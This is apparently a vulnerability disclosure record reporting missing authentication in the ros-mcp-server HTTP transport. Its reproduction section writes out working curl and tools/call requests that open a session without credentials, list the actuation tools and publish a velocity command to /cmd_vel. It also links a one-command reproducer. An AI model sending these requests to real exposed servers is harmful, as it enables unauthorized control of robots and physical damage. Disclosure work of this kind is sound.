# ROS-MCP-03 — VulnCheck submission record

| Field | Value |
|---|---|
| Finding | ROS-MCP-03, missing authentication on the HTTP transport |
| Case ID | `e89ce73e-f6b0-4241-ad14-487c5ea33ba5` |
| Submitted | 2026-12-13 |
| CWE | CWE-306 |
| CVSS 3.1 | 9.1 — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H` |
| Product | ros-mcp-server (PyPI package ros-mcp) 3.0.1 through 3.1.2 |
| Tested | 3.1.2 (PyPI sdist sha256 `612c89c5…`, tag `476591ac`) |

The text below is the "Vulnerability Details" field as supplied for this report.

----- BEGIN TEXT -----

Summary
ros-mcp-server starts its streamable-http transport with FastMCP and no
authentication (ros_mcp/main.py sets no auth=). The project docs recommend
`--host 0.0.0.0` for remote use. Any host that can reach the port can create an
MCP session with no credentials, list all 31 tools, and call actuation tools
such as publish_once, publish_for_durations, call_service, send_action_goal,
set_parameter and delete_parameter. There is also no Host or Origin check.

Impact
An unauthenticated network caller can publish arbitrary ROS messages and invoke
exposed services and actions. This can enable unauthorized robot control,
depending on the connected robot's configuration. Integrity is High because any
topic or service call is accepted. Availability is High because the same access
reaches controller input topics and can set or delete parameters. Physical motion
was not demonstrated: the test used a stand-in rosbridge with no robot.

Reproduction
1. Install and start, as the docs show:
   uvx --from ros-mcp==3.1.2 ros-mcp --transport streamable-http --host 0.0.0.0 --port 9010
2. Initialize with no auth header:
   curl -i -X POST http://127.0.0.1:9010/mcp \
     -H 'Content-Type: application/json' \
     -H 'Accept: application/json, text/event-stream' \
     --data '{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"curl","version":"0"}}}'
   Result: HTTP/1.1 200 OK and an mcp-session-id header.
3. List tools with that session:
   POST /mcp with header mcp-session-id: <id> and body
   {"jsonrpc":"2.0","id":2,"method":"tools/list"}
   Result: 31 tools.
4. Point the server at a rosbridge and publish, using the same session:
   tools/call connect_to_robot {"ip":"127.0.0.1","port":9090}
   tools/call publish_once {"topic":"/cmd_vel","msg_type":"geometry_msgs/msg/Twist","msg":{"linear":{"x":0.42,"y":0.0,"z":0.0},"angular":{"x":0.0,"y":0.0,"z":0.0}}}
5. Watch the rosbridge endpoint. It receives:
   {"op":"publish","topic":"/cmd_vel","msg":{"linear":{"x":0.42,"y":0.0,"z":0.0}}}

Proof of concept
Full chain and one-command reproducer:
https://github.com/Teycir/ros-mcp-server-cve
reproduce.sh fetches 3.1.2, starts the server and a stand-in rosbridge, and
prints 8 checks. Evidence, including the raw 200 response, the tool list, the
captured rosbridge frame, the server log and dependency versions, is in
evidence/e2e_20261213T205535Z_*. The affected configuration requires the HTTP
transport on a reachable interface. The default bind is 127.0.0.1, which limits
reach. DNS rebinding against a localhost bind is possible in theory (no Host or
Origin check) but was not demonstrated.

----- END TEXT -----
